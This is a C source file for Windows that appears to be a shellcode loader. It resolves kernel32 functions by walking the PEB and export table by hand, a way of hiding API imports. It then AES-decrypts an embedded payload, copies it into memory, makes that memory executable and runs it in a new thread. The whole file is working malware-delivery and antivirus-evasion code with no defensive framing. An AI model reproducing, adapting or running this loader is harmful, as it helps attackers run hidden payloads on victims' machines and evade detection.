#include <stdio.h>
#include <Windows.h>
#include <winternl.h>
#include <bcrypt.h>
#include <ntstatus.h>
#include "bum.h"

#pragma comment(lib, "bcrypt.lib")

BOOL IsStringEqual(IN LPCWSTR Str1, IN LPCWSTR Str2) {
    if (Str1 == NULL || Str2 == NULL)
        return FALSE;

    return CompareStringOrdinal(Str1, -1, Str2, -1, TRUE) == CSTR_EQUAL;
}

HMODULE CustomGetModuleHandle(IN LPCWSTR szModuleName) {
    PPEB pPeb = (PPEB)(__readgsqword(0x60));
    PPEB_LDR_DATA pLdr = (PPEB_LDR_DATA)(pPeb->Ldr);
    PLDR_DATA_TABLE_ENTRY pDte = (PLDR_DATA_TABLE_ENTRY)(pLdr->InMemoryOrderModuleList.Flink);

    while (pDte) {
        if (pDte->FullDllName.Length != 0) {
            wprintf(L"[+] %s \n", pDte->FullDllName.Buffer);
            if (IsStringEqual(pDte->FullDllName.Buffer, szModuleName)) {
                wprintf(L"[+] Dll Found: %s at 0x%p \n", pDte->FullDllName.Buffer, pDte->Reserved2[0]);
                return (HMODULE)pDte->Reserved2[0];
            }
        }
        else {
            break;
        }
        pDte = *(PLDR_DATA_TABLE_ENTRY*)(pDte);
    }
    return NULL;
}

FARPROC CustomGetProcAddress(IN HMODULE hModule, IN LPCSTR LpApiName) {
    PBYTE pBase = (PBYTE)hModule;

    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)pBase;
    PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)(pBase + dosHeader->e_lfanew);
    IMAGE_OPTIONAL_HEADER optionHeader = ntHeaders->OptionalHeader;

    PIMAGE_EXPORT_DIRECTORY exportDirectory = (PIMAGE_EXPORT_DIRECTORY)(pBase + optionHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);
    printf("Number of Functions: %d\n", exportDirectory->NumberOfFunctions);

    PDWORD FunctionNameArray = (PDWORD)(pBase + exportDirectory->AddressOfNames);
    PDWORD FunctionAddrressArray = (PDWORD)(pBase + exportDirectory->AddressOfFunctions);
    PWORD FunctionNameOrdinalsArray = (PWORD)(pBase + exportDirectory->AddressOfNameOrdinals);

    for (DWORD i = 0; i < exportDirectory->NumberOfFunctions; i++) {
        char* pFunctionName = (char*)(pBase + FunctionNameArray[i]);
        DWORD wFunctionOrdinal = FunctionNameOrdinalsArray[i];
        PVOID pFunctionAddress = (PVOID)(pBase + FunctionAddrressArray[wFunctionOrdinal]);
        if (strcmp(LpApiName, pFunctionName) == 0) {
            printf("[%d] Name: %s | Ordinal: %d | Address: 0x%p \n", i, pFunctionName, wFunctionOrdinal, pFunctionAddress);
            return pFunctionAddress;
        }
    }
    return NULL;
}

BOOL AesDecrypt(PBYTE pbCipher, DWORD cbCipher, PBYTE pbKey, PBYTE pbIV, PBYTE* ppPlain, DWORD* pcbPlain) {
    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_KEY_HANDLE hKey = NULL;
    NTSTATUS status = STATUS_SUCCESS;
    DWORD cbResult = 0, cbKeyObject = 0;
    PBYTE pbKeyObject = NULL;
    BOOL ok = FALSE;

    if (cbCipher == 0 || (cbCipher % 16) != 0) {
        printf("[-] Invalid cbCipher = %lu (mod 16 = %lu)\n", cbCipher, cbCipher % 16);
        return FALSE;
    }

    do {
        status = BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, NULL, 0);
        if (!BCRYPT_SUCCESS(status)) { printf("[-] OpenAlg: 0x%08X\n", status); break; }

        status = BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE,
            (PBYTE)BCRYPT_CHAIN_MODE_CBC, sizeof(BCRYPT_CHAIN_MODE_CBC), 0);
        if (!BCRYPT_SUCCESS(status)) { printf("[-] SetProp CBC: 0x%08X\n", status); break; }

        status = BCryptGetProperty(hAlg, BCRYPT_OBJECT_LENGTH,
            (PBYTE)&cbKeyObject, sizeof(cbKeyObject), &cbResult, 0);
        if (!BCRYPT_SUCCESS(status)) { printf("[-] GetProp ObjLen: 0x%08X\n", status); break; }

        pbKeyObject = (PBYTE)HeapAlloc(GetProcessHeap(), 0, cbKeyObject);
        if (!pbKeyObject) { printf("[-] HeapAlloc keyObject failed\n"); break; }

        status = BCryptGenerateSymmetricKey(hAlg, &hKey,
            pbKeyObject, cbKeyObject, pbKey, 32, 0);
        if (!BCRYPT_SUCCESS(status)) { printf("[-] GenSymKey: 0x%08X\n", status); break; }

        status = BCryptDecrypt(hKey, pbCipher, cbCipher, NULL, pbIV, 16,
                               NULL, 0, &cbResult, BCRYPT_BLOCK_PADDING);
        if (!BCRYPT_SUCCESS(status)) { printf("[-] Decrypt size query: 0x%08X\n", status); break; }

        PBYTE pbPlain = (PBYTE)HeapAlloc(GetProcessHeap(), 0, cbResult);
        if (!pbPlain) { printf("[-] HeapAlloc plain failed\n"); break; }

        status = BCryptDecrypt(hKey, pbCipher, cbCipher, NULL, pbIV, 16,
                               pbPlain, cbResult, &cbResult, BCRYPT_BLOCK_PADDING);
        if (!BCRYPT_SUCCESS(status)) {
            printf("[-] Decrypt failed: 0x%08X\n", status);
            HeapFree(GetProcessHeap(), 0, pbPlain);
            break;
        }

        *ppPlain = pbPlain;
        *pcbPlain = cbResult;
        ok = TRUE;
    } while (0);

    if (hKey) BCryptDestroyKey(hKey);
    if (hAlg) BCryptCloseAlgorithmProvider(hAlg, 0);
    if (pbKeyObject) HeapFree(GetProcessHeap(), 0, pbKeyObject);
    return ok;
}

int main(int argc, char* argv[]) {
    myVirtualAllocEx pVirtualAllocEx = (myVirtualAllocEx)CustomGetProcAddress(CustomGetModuleHandle(L"kernel32.dll"), "VirtualAllocEx");
    myVirtualProtectEx pVirtualProtectEx = (myVirtualProtectEx)CustomGetProcAddress(CustomGetModuleHandle(L"kernel32.dll"), "VirtualProtectEx");
    myCreateThread pCreateThread = (myCreateThread)CustomGetProcAddress(CustomGetModuleHandle(L"kernel32.dll"), "CreateThread");

    printf("pVirtualAllocEx: 0x%p \n", pVirtualAllocEx);
    printf("pVirtualProtectEx: 0x%p \n", pVirtualProtectEx);
    printf("pCreateThread: 0x%p \n", pCreateThread);

    // Since buf[] starts with the 16-byte IV followed by the ciphertext:
    PBYTE pbIV     = (PBYTE)buf;              // first 16 bytes = IV
    PBYTE pCipher  = (PBYTE)buf + 16;         // remaining = ciphertext
    DWORD cbCipher = (DWORD)sizeof(buf) - 16;

    printf("[*] sizeof(buf) = %zu, cbCipher = %lu (mod 16 = %lu)\n",
           sizeof(buf), cbCipher, cbCipher % 16);

    PBYTE pPlain = NULL;
    DWORD cbPlain = 0;

    if (!AesDecrypt(pCipher, cbCipher, AesKey, pbIV, &pPlain, &cbPlain)) {
        printf("[-] AES decrypt failed\n");
        getchar();
        return EXIT_FAILURE;
    }
    printf("[+] Decrypted %lu bytes at 0x%p\n", cbPlain, pPlain);

    LPVOID memwrote = pVirtualAllocEx(GetCurrentProcess(), NULL, cbPlain,
                                      MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!memwrote) {
        printf("[-] VirtualAllocEx failed\n");
        HeapFree(GetProcessHeap(), 0, pPlain);
        getchar();
        return EXIT_FAILURE;
    }
    printf("Wrote at 0x%p\n", memwrote);

    memcpy(memwrote, pPlain, cbPlain);

    printf("[+] First 16 bytes: ");
    PBYTE pCheck = (PBYTE)memwrote;
    for (int i = 0; i < 16 && i < (int)cbPlain; i++) {
        printf("%02X ", pCheck[i]);
    }
    printf("\n");

    HeapFree(GetProcessHeap(), 0, pPlain);

    DWORD dwOldProtection = 0;
    pVirtualProtectEx(GetCurrentProcess(), memwrote, cbPlain, PAGE_EXECUTE_READWRITE, &dwOldProtection);

    HANDLE hThread = pCreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)memwrote, NULL, 0, NULL);
    if (!hThread) {
        printf("[-] CreateThread failed: %lu\n", GetLastError());
        getchar();
        return EXIT_FAILURE;
    }
    printf("[+] Thread started: 0x%p\n", hThread);

    WaitForSingleObject(hThread, INFINITE);

    getchar();
    return EXIT_SUCCESS;
}
